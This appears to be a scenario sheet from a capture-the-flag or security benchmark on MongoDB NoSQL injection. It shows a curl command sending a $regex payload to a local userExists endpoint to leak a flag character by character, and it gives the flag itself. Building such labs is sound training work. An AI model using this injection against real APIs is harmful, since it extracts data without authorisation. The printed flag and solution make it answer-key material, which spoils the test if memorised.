# Scenario 015 — MongoDB $regex enumeration of flag

**Port:** 8015 · **Difficulty:** medium · **Mode:** black-box · **Vuln:** NOSQLI-REGEX

Use $regex to enumerate the flag character-by-character (returns boolean):
```bash
curl -H content-type:application/json -d '{"username":{"$regex":"^FLAG\\{"}}' \
  http://localhost:8015/api/userExists   # {"exists":true}
```
A small script binary-searches each char to recover the full flag.

## Flag
`FLAG{43aa25ed7afe906867ce80241e33ff05}`
